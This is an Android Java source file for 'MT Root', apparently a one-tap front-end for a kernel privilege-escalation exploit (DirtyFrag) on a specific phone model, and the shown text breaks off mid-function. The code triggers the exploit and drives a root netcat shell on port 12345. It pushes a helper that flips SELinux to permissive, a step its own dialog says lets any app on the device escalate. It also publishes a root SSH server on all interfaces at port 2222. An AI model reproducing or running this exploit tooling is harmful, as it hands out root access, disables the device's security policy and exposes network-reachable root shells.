package xyz.mrjiang32.mtroot;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.Context;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.InetAddresses;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.text.InputType;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.Window;
import android.view.inputmethod.EditorInfo;
import android.widget.Button;
import android.widget.CompoundButton;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.Switch;
import android.widget.TextView;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.RandomAccessFile;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.Inet4Address;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.NetworkInterface;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.SocketTimeoutException;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.util.Enumeration;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/**
 * xyz.mrjiang32.mtroot — minimal DirtyFrag (CVE-2026-43284) front-end.
 *
 * UI:
 *   - one-tap exploit trigger
 *   - "Publish" switch: bundles OpenSSH sshd, publishes a root SSH shell on
 *     0.0.0.0:2222 while on (stopped when off); login by public key or by
 *     the random password shown in the SSH info card
 *   - live log + command box that sends lines to the root shell
 *
 * Root shell backend: payload v7-init delivers an **init-domain** shell that runs
 * `setenforce 0` first, then the nc listener on 12345 (v6 fell into u:r:shell:s0)
 * (uid=0, u:r:shell:s0).  The bundled OpenSSH runtime is shipped inside the
 * APK as an uncompressed asset (assets/sshruntime.tar.gz); the root shell
 * copies its bytes straight out of base.apk and extracts them to
 * /data/local/tmp/d (created root-owned by init).
 *
 * License: GPL-2.0-only (derived from DirtyFrag, GPL-2.0-only).
 */
public class MainActivity extends Activity {

    private static final int ROOT_PORT = 12345;
    private static final int SSH_PORT = 2222;
    private static final String RUNTIME_DIR = "/data/local/tmp/d";
    private static final String RUNTIME_VER = "2";
    /** adb push 到这里的运行时包优先于 APK 内条目（绕开全部 zip 解析） */
    private static final String STAGED_RUNTIME = "/data/local/tmp/sshruntime.tar.gz";
    private static final String SELOFF_PATH = "/data/local/tmp/d/seloff";
    private static final String PW_CHARS =
            "abcdefghjkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789";

    private static final int C_BG = Color.parseColor("#0B1220");
    private static final int C_CARD = Color.parseColor("#161B22");
    private static final int C_FG = Color.parseColor("#E6EDF3");
    private static final int C_MUTED = Color.parseColor("#8B949E");
    private static final int C_LOG = Color.parseColor("#0D1117");
    private static final int C_GREEN = Color.parseColor("#3FB950");
    private static final int C_BLUE = Color.parseColor("#58A6FF");
    private static final int C_RED = Color.parseColor("#F85149");

    private TextView statusView;
    private TextView sshInfoView;
    private TextView logView;
    private EditText cmdInput;
    private Button rootBtn;
    private Switch publishSwitch;

    private String sshPassword;
    private boolean sshUp;
    private boolean busy;
    private boolean suppressSwitch;

    private final Handler ui = new Handler(Looper.getMainLooper());
    private final ExecutorService bg = Executors.newSingleThreadExecutor();
    private final ExecutorService cmdExec = Executors.newSingleThreadExecutor();

    // ---------------------------------------------------------------- lifecycle

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Window w = getWindow();
        w.setStatusBarColor(C_BG);
        w.setNavigationBarColor(C_BG);
        SharedPreferences sp = prefs();
        sshPassword = sp.getString("pw", null);
        if (sshPassword == null || sshPassword.length() < 8) {
            sshPassword = genPassword();
            sp.edit().putString("pw", sshPassword).apply();
        }
        buildUi();
        appendLog("MT Root 就绪。先点「一键获取 Root」，再打开 Publish 发布 SSH。");
        refreshState();
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        bg.shutdownNow();
        cmdExec.shutdownNow();
    }

    // ---------------------------------------------------------------- UI

    private int dp(int v) {
        return Math.round(TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v,
                getResources().getDisplayMetrics()));
    }

    private GradientDrawable round(int color) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(color);
        g.setCornerRadius(dp(12));
        return g;
    }

    private void buildUi() {
        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(true);
        scroll.setBackgroundColor(C_BG);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int pad = dp(18);
        root.setPadding(pad, dp(26), pad, pad);
        scroll.addView(root, new ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        TextView title = new TextView(this);
        title.setText("MT Root");
        title.setTextColor(C_FG);
        title.setTextSize(28);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        root.addView(title);

        TextView sub = new TextView(this);
        sub.setText("DirtyFrag · CVE-2026-43284 · NDL-W00 · 内置 OpenSSH");
        sub.setTextColor(C_MUTED);
        sub.setTextSize(12);
        sub.setPadding(0, dp(2), 0, dp(16));
        root.addView(sub);

        statusView = new TextView(this);
        statusView.setText("状态检测中…");
        statusView.setTextColor(C_MUTED);
        statusView.setTextSize(14);
        statusView.setPadding(dp(14), dp(14), dp(14), dp(14));
        statusView.setBackground(round(C_CARD));
        root.addView(statusView, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        rootBtn = new Button(this);
        rootBtn.setText("一键获取 Root");
        rootBtn.setAllCaps(false);
        rootBtn.setTextColor(Color.WHITE);
        rootBtn.setTextSize(17);
        rootBtn.setTypeface(Typeface.DEFAULT_BOLD);
        rootBtn.setBackground(round(Color.parseColor("#238636")));
        rootBtn.setPadding(dp(8), dp(14), dp(8), dp(14));
        LinearLayout.LayoutParams bp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        bp.topMargin = dp(14);
        root.addView(rootBtn, bp);
        rootBtn.setOnClickListener(v -> onRootClicked());

        addSection(root, "SSH 服务 · 内置 OpenSSH", true);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setBackground(round(C_CARD));
        row.setPadding(dp(14), dp(10), dp(10), dp(10));

        LinearLayout texts = new LinearLayout(this);
        texts.setOrientation(LinearLayout.VERTICAL);
        TextView pubTitle = new TextView(this);
        pubTitle.setText("Publish · 对局域网开放");
        pubTitle.setTextColor(C_FG);
        pubTitle.setTextSize(15);
        texts.addView(pubTitle);
        TextView pubDesc = new TextView(this);
        pubDesc.setText("开启后监听 0.0.0.0:2222；关闭即停止 sshd");
        pubDesc.setTextColor(C_MUTED);
        pubDesc.setTextSize(11);
        texts.addView(pubDesc);
        row.addView(texts, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        publishSwitch = new Switch(this);
        publishSwitch.setShowText(false);
        row.addView(publishSwitch);
        publishSwitch.setOnCheckedChangeListener((b, checked) -> {
            if (suppressSwitch) return;
            onPublishToggled(checked);
        });

        LinearLayout.LayoutParams rp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rp.topMargin = dp(2);
        root.addView(row, rp);

        sshInfoView = new TextView(this);
        sshInfoView.setText("SSH：未启动");
        sshInfoView.setTextColor(C_BLUE);
        sshInfoView.setTextSize(12);
        sshInfoView.setTypeface(Typeface.MONOSPACE);
        sshInfoView.setPadding(dp(14), dp(10), dp(14), dp(10));
        sshInfoView.setBackground(round(C_CARD));
        sshInfoView.setTextIsSelectable(true);
        LinearLayout.LayoutParams sp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        sp.topMargin = dp(10);
        root.addView(sshInfoView, sp);

        Button pwBtn = new Button(this);
        pwBtn.setText("重新生成 SSH 密码");
        pwBtn.setAllCaps(false);
        pwBtn.setTextColor(C_BLUE);
        pwBtn.setTextSize(12);
        pwBtn.setBackground(round(C_CARD));
        pwBtn.setPadding(dp(12), dp(6), dp(12), dp(6));
        pwBtn.setOnClickListener(v -> onRegenPassword());
        LinearLayout.LayoutParams pwp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        pwp.topMargin = dp(8);
        pwp.gravity = Gravity.END;
        root.addView(pwBtn, pwp);

        Button selBtn = new Button(this);
        selBtn.setText("关闭 SELinux（实验）· 先自检");
        selBtn.setAllCaps(false);
        selBtn.setTextColor(C_RED);
        selBtn.setTextSize(12);
        selBtn.setBackground(round(C_CARD));
        selBtn.setPadding(dp(12), dp(6), dp(12), dp(6));
        selBtn.setOnClickListener(v -> onSelOffClicked());
        LinearLayout.LayoutParams selp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        selp.topMargin = dp(8);
        selp.gravity = Gravity.END;
        root.addView(selBtn, selp);

        addSection(root, "日志", false);

        logView = new TextView(this);
        logView.setTextColor(Color.parseColor("#C9D1D9"));
        logView.setTextSize(11);
        logView.setTypeface(Typeface.MONOSPACE);
        logView.setPadding(dp(12), dp(12), dp(12), dp(12));
        logView.setBackground(round(C_LOG));
        logView.setTextIsSelectable(true);
        logView.setMinHeight(dp(180));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(8);
        root.addView(logView, lp);

        LinearLayout cmdRow = new LinearLayout(this);
        cmdRow.setOrientation(LinearLayout.HORIZONTAL);
        cmdRow.setGravity(Gravity.CENTER_VERTICAL);
        cmdRow.setBackground(round(C_CARD));
        cmdRow.setPadding(dp(6), dp(6), dp(6), dp(6));

        cmdInput = new EditText(this);
        cmdInput.setHint("输入命令，发送到 root shell…");
        cmdInput.setHintTextColor(C_MUTED);
        cmdInput.setTextColor(C_FG);
        cmdInput.setTextSize(12);
        cmdInput.setTypeface(Typeface.MONOSPACE);
        cmdInput.setSingleLine(true);
        cmdInput.setBackgroundColor(Color.TRANSPARENT);
        cmdInput.setPadding(dp(10), dp(10), dp(10), dp(10));
        cmdInput.setInputType(InputType.TYPE_CLASS_TEXT
                | InputType.TYPE_TEXT_FLAG_NO_SUGGESTIONS);
        cmdInput.setImeOptions(EditorInfo.IME_ACTION_SEND | EditorInfo.IME_FLAG_NO_EXTRACT_UI);
        cmdInput.setOnEditorActionListener((v, actionId, ev) -> {
            if (actionId == EditorInfo.IME_ACTION_SEND) {
                sendCommand();
                return true;
            }
            return false;
        });
        cmdRow.addView(cmdInput, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        Button sendBtn = new Button(this);
        sendBtn.setText("发送");
        sendBtn.setAllCaps(false);
        sendBtn.setTextColor(Color.WHITE);
        sendBtn.setTextSize(13);
        sendBtn.setTypeface(Typeface.DEFAULT_BOLD);
        sendBtn.setBackground(round(Color.parseColor("#1F6FEB")));
        sendBtn.setPadding(dp(12), dp(8), dp(12), dp(8));
        sendBtn.setOnClickListener(v -> sendCommand());
        LinearLayout.LayoutParams sendLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        sendLp.leftMargin = dp(6);
        cmdRow.addView(sendBtn, sendLp);

        LinearLayout.LayoutParams cmdLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        cmdLp.topMargin = dp(8);
        root.addView(cmdRow, cmdLp);

        TextView footer = new TextView(this);
        footer.setText("License: GPL-2.0-only · 源码 github.com/fzsz-mrjiang32/DirtyFrag-NDL-W00");
        footer.setTextColor(C_MUTED);
        footer.setTextSize(10);
        footer.setPadding(0, dp(14), 0, dp(6));
        root.addView(footer);

        setContentView(scroll);
    }

    private void addSection(LinearLayout parent, String text, boolean topGap) {
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextColor(C_MUTED);
        t.setTextSize(12);
        t.setTypeface(Typeface.DEFAULT_BOLD);
        t.setPadding(0, dp(topGap ? 22 : 20), 0, dp(8));
        parent.addView(t);
    }

    // ---------------------------------------------------------------- logging / state

    private void appendLog(String s) {
        if (s == null) return;
        final String line = s.endsWith("\n") ? s : s + "\n";
        if (Looper.myLooper() == Looper.getMainLooper()) {
            logView.append(line);
        } else {
            ui.post(() -> logView.append(line));
        }
    }

    private void setSwitchSilently(boolean checked) {
        suppressSwitch = true;
        publishSwitch.setChecked(checked);
        suppressSwitch = false;
    }

    private void setBusy(final boolean b) {
        busy = b;
        rootBtn.setEnabled(!b);
        publishSwitch.setEnabled(!b);
        rootBtn.setText(b ? "处理中…" : "一键获取 Root");
    }

    private void setStatus(boolean rootOnline, boolean sshOnline) {
        sshUp = sshOnline;
        if (rootOnline && sshOnline) {
            statusView.setText("● Root 在线 · SSH 已发布 0.0.0.0:" + SSH_PORT);
            statusView.setTextColor(C_BLUE);
        } else if (rootOnline) {
            statusView.setText("● Root 在线（:" + ROOT_PORT + "）· SSH 未启动");
            statusView.setTextColor(C_GREEN);
        } else {
            statusView.setText("○ Root 未就绪 · 点上方按钮触发 DirtyFrag");
            statusView.setTextColor(C_MUTED);
        }
    }

    private void showSshInfo(boolean on) {
        if (!on) {
            sshInfoView.setText("SSH：未启动\n密码: " + sshPassword);
            return;
        }
        File key = externalKeyFile();
        String ip = localIp();
        sshInfoView.setText("ssh -i mtroot_id_ed25519 -p " + SSH_PORT + " root@" + ip
                + "\n密码: " + sshPassword + "  （ssh -o PubkeyAuthentication=no -p " + SSH_PORT
                + " root@" + ip + "）"
                + "\n私钥文件: " + key.getAbsolutePath());
    }

    /** Send the text-box command to the root shell and append its output to the log. */
    private void sendCommand() {
        if (cmdInput == null) return;
        final String cmd = cmdInput.getText().toString().trim();
        if (cmd.isEmpty()) return;
        cmdInput.setText("");
        appendLog("$ " + cmd);
        cmdExec.execute(() -> {
            try {
                if (!rootOnline()) {
                    appendLog("[!] root shell 不在线，先点「一键获取 Root」");
                    return;
                }
                String send = cmd;
                if (cmd.matches("^(cd|export|set|alias|unset)\b.*")) send = cmd + "\npwd"; // 这些本来不产生输出
                String out = rootExec(send, 30000);
                String trim = out.trim();
                if (trim.isEmpty()) {
                    // (no output) 有两种情况：命令本身就该无输出（cd/export/…），或找不到命令
                    String first = cmd.trim().split("[ \t;|&]+", 2)[0];
                    String probe = rootExec("command -v " + first + " >/dev/null 2>&1 && echo __HAVE__ || echo __MISS__", 5000).trim();
                    trim = "__MISS__".equals(probe) ? ("(无输出，且命令不存在: " + first + ")")
                                                    : ("(无输出 — 可能本来就不产生输出；当前目录: "
                                                       + rootExec("pwd", 4000).trim() + ")");
                }
                appendLog(trim.isEmpty() ? "(无输出)" : trim);
            } catch (Throwable t) {
                appendLog("[!] " + t.getMessage());
            }
        });
    }

    private void onRegenPassword() {
        if (busy) return;
        sshPassword = genPassword();
        prefs().edit().putString("pw", sshPassword).apply();
        appendLog("[*] 已生成新的 SSH 密码: " + sshPassword);
        showSshInfo(false);
        // If sshd is up, restart it with the new password (no network on the main thread).
        if (!sshUp) return;
        setBusy(true);
        appendLog("[*] 用新密码重启 sshd…");
        bg.execute(() -> {
            boolean ok = false;
            try {
                startPublishSsh();
                ok = true;
                appendLog("[*] sshd 已用新密码重启");
            } catch (Throwable t) {
                appendLog("[!] 重启失败：" + t.getMessage());
            }
            final boolean fok = ok;
            final boolean r = rootOnline();
            final boolean s = fok || sshOnline();
            ui.post(() -> {
                setBusy(false);
                setSwitchSilently(s);
                setStatus(r, s);
                showSshInfo(s);
            });
        });
    }

    private void refreshState() {
        bg.execute(() -> {
            final boolean r = rootOnline();
            final boolean s = sshOnline();
            ui.post(() -> {
                setSwitchSilently(s);
                setStatus(r, s);
                showSshInfo(s);
            });
        });
    }

    // ---------------------------------------------------------------- actions

    private void onRootClicked() {
        if (busy) return;
        setBusy(true);
        appendLog("—— 一键获取 Root ——");
        bg.execute(() -> {
            try {
                ensureRoot();
                appendLog("[+] root shell 就绪（域/SELinux 状态见上一行「通道上下文」）");
            } catch (Throwable t) {
                appendLog("[!] " + t.getMessage());
            }
            final boolean r = rootOnline();
            final boolean s = sshOnline();
            ui.post(() -> {
                setBusy(false);
                setStatus(r, s);
                showSshInfo(s);
            });
        });
    }

    /**
     * SELinux 关闭（实验）：CVE-2026-143204 → enforcing 1→0。
     * 先推 seloff 资产 → --check 只读自检；**门禁不过一律不跑 --go**（实测会 kernel panic）。
     * 门禁：bpf(MAP_CREATE) 可用、/sys/kernel/slab/<cache>/cpu_partial 可写、kallsyms 能解出地址。
     */
    private void onSelOffClicked() {
        if (busy) return;
        setBusy(true);
        appendLog("—— SELinux 关闭（实验）——");
        bg.execute(() -> {
            try {
                ensureRoot();
                if (!streamAssetToRoot("seloff", SELOFF_PATH)) {
                    appendLog("[!] seloff 推送失败");
                } else {
                    rootExec("chmod 755 " + SELOFF_PATH + " 2>&1; echo __CHMOD__", 5000);
                    String chk = rootExec(SELOFF_PATH + " --check 2>&1", 15000);
                    appendLog("[check] " + chk.replace('\n', ' ').trim());
                    boolean blocked = chk.contains("DENIED") || chk.contains("不可写")
                            || chk.contains("打码") || chk.contains("=absent");
                    if (blocked) {
                        appendLog("[!] 门禁未过：当前域缺少 bpf / sysfs 写 / 可读 kallsyms 之一，"
                                + "跑 --go 会 kernel panic，已拒绝执行（详见 docs/SELOFF.md）");
                    } else {
                        ui.post(() -> new AlertDialog.Builder(this)
                                .setTitle("确认关闭 SELinux？")
                                .setMessage("将运行 CVE-2026-143204 写原语把 enforcing 置 0。\n"
                                        + "本 boot 内不可恢复（重启才回来），期间设备上任何应用都能借道提权。\n"
                                        + "真机未验；仅在门禁全部通过时才会走到这里。")
                                .setNegativeButton("取消", null)
                                .setPositiveButton("执行", (d, w) -> runSelOffGo())
                                .show());
                    }
                }
            } catch (Throwable t) {
                appendLog("[!] " + t.getMessage());
            } finally {
                ui.post(() -> setBusy(false));
            }
        });
    }

    private void runSelOffGo() {
        setBusy(true);
        bg.execute(() -> {
            try {
                String out = rootExec(SELOFF_PATH + " --go --attempts=16 --delay-us=8 2>&1", 120000);
                appendLog("[go] " + out.replace('\n', ' ').trim());
                String ctx = rootExec("id -u; id -Z; getenforce 2>&1 | head -1", 5000);
                appendLog("[i] 通道上下文: " + ctx.replace('\n', ' ').trim());
            } catch (Throwable t) {
                appendLog("[!] --go 异常：" + t.getMessage());
            } finally {
                ui.post(() -> setBusy(false));
            }
        });
    }

    private void onPublishToggled(final boolean checked) {
        if (busy) return;
        setBusy(true);
        if (checked) {
            appendLog("—— 启动 Publish SSH ——");
            bg.execute(() -> {
                boolean ok = false;
                try {
                    startPublishSsh();
                    ok = true;
                    appendLog("[+] SSH 已发布：0.0.0.0:" + SSH_PORT + "（root，密钥/密码登录）");
                } catch (Throwable t) {
                    appendLog("[!] 启动失败：" + t.getMessage());
                }
                final boolean fok = ok;
                final boolean r = rootOnline();
                ui.post(() -> {
                    setBusy(false);
                    setSwitchSilently(fok);
                    setStatus(r, fok);
                    showSshInfo(fok);
                });
            });
        } else {
            appendLog("—— 停止 Publish SSH ——");
            bg.execute(() -> {
                try {
                    if (rootOnline()) stopPublishSsh();
                    appendLog("[*] SSH 已停止");
                } catch (Throwable t) {
                    appendLog("[!] 停止失败：" + t.getMessage());
                }
                final boolean r = rootOnline();
                ui.post(() -> {
                    setBusy(false);
                    setSwitchSilently(false);
                    setStatus(r, false);
                    showSshInfo(false);
                });
            });
        }
    }

    // ---------------------------------------------------------------- root / ssh

    private boolean rootOnline() {
        Socket s = new Socket();
        try {
            s.connect(new InetSocketAddress("127.0.0.1", ROOT_PORT), 700);
            return true;
        } catch (Exception e) {
            return false;
        } finally {
            try { s.close(); } catch (Exception ignored) {}
        }
    }

    private boolean sshOnline() {
        Socket s = new Socket();
        try {
            s.connect(new InetSocketAddress("127.0.0.1", SSH_PORT), 700);
            return true;
        } catch (Exception e) {
            return false;
        } finally {
            try { s.close(); } catch (Exception ignored) {}
        }
    }

    private void ensureRoot() throws Exception {
        if (rootOnline()) { probeContext(); return; }
        appendLog("[*] 触发 DirtyFrag（libdfroot.so）…");
        String out = triggerExploit();
        appendLog("[*] exploit: " + out.replace('\n', ' ').trim());
        long end = SystemClock.uptimeMillis() + 15000L;
        while (SystemClock.uptimeMillis() < end) {
            if (rootOnline()) { probeContext(); return; }
            Thread.sleep(300);
        }
        throw new IOException("触发后 12345 无响应。可能原因："
                + "\n  1) 本次开机已触发过（/dev/df 是每 boot 一次性 guard）→ 重启后再试；"
                + "\n  2) loopback 变体的 nc 需要本机 toybox 支持 -s → 换 any 变体积；"
                + "\n  3) init 转域被策略拒绝（entrypoint/transition）→ 回退 v6 shell 包"
                + "（logs 里 id -Z 是判定依据）");
    }

    /** 打印交付进程的真实上下文：v8 期望 `0 u:r:shell:s0 Permissive` */
    private void probeContext() {
        try {
            String d = rootExec("id -u; id -Z; getenforce 2>&1 | head -1", 4000);
            appendLog("[i] 通道上下文: " + d.replace('\n', ' ').trim());
            if (d.contains("Permissive")) hardenListener();
        } catch (Exception ignored) { }
    }

    /**
     * permissive 之后才有机会：把 root 通道收紧成仅回环（v6 的 nc 绑的是 0.0.0.0）。
     * 规则只作用于该 dport，且重启即失效；失败不致命，只记录。
     */
    private void hardenListener() {
        try {
            String r = rootExec("for B in iptables ip6tables; do command -v $B >/dev/null 2>&1 && "
                    + "$B -I INPUT -p tcp --dport " + ROOT_PORT + " -i lo -j ACCEPT 2>&1 && "
                    + "$B -I INPUT -p tcp --dport " + ROOT_PORT + " ! -i lo -j DROP 2>&1; done; echo __GUARD__", 8000);
            appendLog(r.contains("__GUARD__")
                    ? "[i] 已把 :" + ROOT_PORT + " 限制为仅回环（iptables，重启失效）"
                    : "[!] 通道收紧未完成，仍可能监听所有网卡：" + r.replace('\n', ' ').trim());
        } catch (Exception ignored) { }
    }

    private void startPublishSsh() throws Exception {
        ensureRoot();
        deployRuntime();

        String setup = "cd " + RUNTIME_DIR + " || exit 1; mkdir -p run var/empty etc; "
                + "ln -sf /system/bin/sh bin/bash; "
                + "[ -f run/ssh_host_ed25519_key ] || ./bin/ssh-keygen -t ed25519 -f run/ssh_host_ed25519_key -N '' -q; "
                + "[ -f run/id_ed25519 ] || ./bin/ssh-keygen -t ed25519 -f run/id_ed25519 -N '' -q; "
                + "cat run/id_ed25519.pub > run/authorized_keys; "
                + "echo " + pwHashHex(sshPassword) + " > etc/pw; chmod 600 etc/pw; "
                + "chmod 600 run/id_ed25519 run/authorized_keys run/ssh_host_ed25519_key; echo __KEYS_OK__";
        String kr = rootExec(setup, 15000);
        if (!kr.contains("__KEYS_OK__")) throw new IOException("密钥初始化失败: " + kr.trim());

        String start = "P=$(cat " + RUNTIME_DIR + "/run/sshd.pid 2>/dev/null); "
                + "[ -n \"$P\" ] && kill \"$P\" 2>/dev/null; sleep 0.2; "
                + "rm -f " + RUNTIME_DIR + "/run/sshd.log; "
                + RUNTIME_DIR + "/bin/sshd -f " + RUNTIME_DIR + "/etc/sshd_config -E "
                + RUNTIME_DIR + "/run/sshd.log; sleep 0.6; "
                + "echo __PID_$(cat " + RUNTIME_DIR + "/run/sshd.pid 2>/dev/null)__; "
                + "tail -2 " + RUNTIME_DIR + "/run/sshd.log";
        String sr = rootExec(start, 10000);
        appendLog("[*] sshd: " + sr.replace('\n', ' ').trim());
        if (!sr.contains("__PID_") || sr.contains("__PID___")) {
            throw new IOException("sshd 启动失败: " + sr.trim());
        }

        // Pull the client private key out of the root shell so the user can use it.
        String keyOut = rootExec("cat " + RUNTIME_DIR + "/run/id_ed25519", 5000);
        int a = keyOut.indexOf("-----BEGIN OPENSSH PRIVATE KEY-----");
        int b = keyOut.indexOf("-----END OPENSSH PRIVATE KEY-----");
        if (a >= 0 && b > a) {
            String pem = keyOut.substring(a, b + "-----END OPENSSH PRIVATE KEY-----".length()) + "\n";
            savePrivateKey(pem);
        } else {
            appendLog("[!] 未能读取客户端私钥");
        }

        long end = SystemClock.uptimeMillis() + 5000L;
        while (SystemClock.uptimeMillis() < end) {
            if (sshOnline()) return;
            Thread.sleep(150);
        }
        throw new IOException("sshd 已启动但 2222 端口未监听");
    }

    private void stopPublishSsh() throws Exception {
        rootExec("P=$(cat " + RUNTIME_DIR + "/run/sshd.pid 2>/dev/null); "
                + "[ -n \"$P\" ] && kill \"$P\" 2>/dev/null; "
                + "rm -f " + RUNTIME_DIR + "/run/sshd.pid; echo __STOP__", 5000);
    }

    /**
     * 把 assets/<name> 送进设备的 devPath。
     * 用 AssetManager.open()：它会**自动 inflate**，因此与 APK 里该条目是 STORED 还是
     * DEFLATE、有没有被安装器重打包/重压缩**完全无关**，也不需要设备端有 unzip。
     * 传输方式：另开一条 root 连接，发 `cat > devPath`，然后写裸字节 + shutdownOutput()
     * （FIN 让 cat 收到 EOF，同时只结束这一条连接，不影响常驻会话）。
     */
    private boolean streamAssetToRoot(String name, String devPath) {
        long sent = 0;
        Socket s = null;
        try {
            s = new Socket();
            s.connect(new InetSocketAddress("127.0.0.1", ROOT_PORT), 1500);
            s.setTcpNoDelay(true);
            OutputStream os = s.getOutputStream();
            os.write(("umask 022; cat > " + devPath + "\n").getBytes(StandardCharsets.UTF_8));
            os.flush();
            InputStream in = getAssets().open(name);
            try {
                byte[] buf = new byte[65536];
                int n;
                while ((n = in.read(buf)) > 0) {
                    os.write(buf, 0, n);
                    sent += n;
                    if ((sent & 0xFFFFF) < n) os.flush();     // ~1MiB 冲一次
                }
                os.flush();
            } finally {
                try { in.close(); } catch (Exception ignored) {}
            }
            s.shutdownOutput();                                // EOF → 远端 cat 收尾
            try { Thread.sleep(400); } catch (InterruptedException ignored) {}
            String wc = rootExec("wc -c < " + devPath + " 2>/dev/null", 5000).trim();
            long got = 0;
            try { got = Long.parseLong(wc.split("\\s+")[0].replaceAll("[^0-9]", "")); }
            catch (Exception ignored) {}
            appendLog("[*] 推送 " + name + "：" + sent + " 字节 → 设备 " + got + " 字节 "
                    + (got == sent ? "✔" : "✗ 长度不一致"));
            return got == sent && sent > 0;
        } catch (Exception e) {
            appendLog("[!] 流式推送失败: " + e);
            return false;
        } finally {
            if (s != null) { try { s.close(); } catch (Exception ignored) {} }
        }
    }

    private void deployRuntime() throws Exception {
        String chk = rootExec("test -x " + RUNTIME_DIR + "/bin/sshd && test -x "
                + RUNTIME_DIR + "/libexec/sshd-session && [ \"$(cat " + RUNTIME_DIR
                + "/etc/.ver 2>/dev/null)\" = \"" + RUNTIME_VER + "\" ] && echo __YES__", 5000);
        if (chk.contains("__YES__")) {
            appendLog("[*] OpenSSH 运行时已就绪（" + RUNTIME_DIR + "）");
            return;
        }
        final String ASSET = "sshruntime.tar.gz";
        final String TGT = RUNTIME_DIR + "/s.tgz";
        String apk = getApplicationInfo().sourceDir;

        // 路 1（主）：AssetManager 读 asset（自动 inflate）→ 直接 cat 写到设备。
        appendLog("[*] 提取 OpenSSH 运行时（路 1：App 侧流式推送）…");
        rootExec("mkdir -p " + RUNTIME_DIR + " 2>/dev/null; rm -f " + TGT + "; echo __MK__", 5000);
        boolean pushed = streamAssetToRoot(ASSET, TGT);
        String cmd = "cd /; rc=8; if [ -f " + TGT + " ]; then "
                + "  { tar xzf " + TGT + " -C " + RUNTIME_DIR + " "
                + "    || gzip -dc " + TGT + " | tar xof - -C " + RUNTIME_DIR + "; }; rc=$?; fi; "
                + "test -x " + RUNTIME_DIR + "/bin/sshd && test -x " + RUNTIME_DIR
                + "/libexec/sshd-session || rc=9; "
                + "[ \"$rc\" = 0 ] && echo " + RUNTIME_VER + " > " + RUNTIME_DIR
                + "/etc/.ver; echo __TAR_${rc}__";

        // 路 2（兜底）：设备端已有预置包（adb push）或系统 unzip 可用时
        if (!pushed) {
            appendLog("[!] 路 1 未成功，改走设备端解包（预置包 / unzip / zip 偏移）…");
            String entry = "assets/" + ASSET;
            long[] loc = findStoredEntry(new File(apk), entry);
            String rawRead = (loc != null)
                    ? ("tail -c +" + (loc[0] + 1) + " \"$A\" | head -c " + loc[1])
                    : ("echo '[mtroot] 偏移法不可用: " + lastZipDiag + "' >&2; false");
            cmd = "cd /; mkdir -p " + RUNTIME_DIR + "/etc; A='" + apk + "'; E=" + entry + "; "
                    + "if [ -f " + STAGED_RUNTIME + " ]; then cat " + STAGED_RUNTIME + "; "
                    + "elif [ -x /system/bin/unzip ]; then /system/bin/unzip -p \"$A\" \"$E\"; "
                    + "else " + rawRead + "; fi | gzip -dc | tar xof - -C " + RUNTIME_DIR
                    + "; rc=$?; test -x " + RUNTIME_DIR + "/bin/sshd && test -x "
                    + RUNTIME_DIR + "/libexec/sshd-session || rc=9; "
                    + "[ \"$rc\" = 0 ] && echo " + RUNTIME_VER + " > " + RUNTIME_DIR
                    + "/etc/.ver; echo __TAR_${rc}__";
        }

        String r = rootExec(cmd, 90000);
        appendLog("[*] deploy: " + r.replace('\n', ' ').trim());
        if (!r.contains("__TAR_0__")) {
            String diag = rootExec("echo \"dir: $(ls -ld " + RUNTIME_DIR + " 2>&1)\"; "
                    + "echo \"tgz: $(ls -l " + TGT + " 2>&1)\"; "
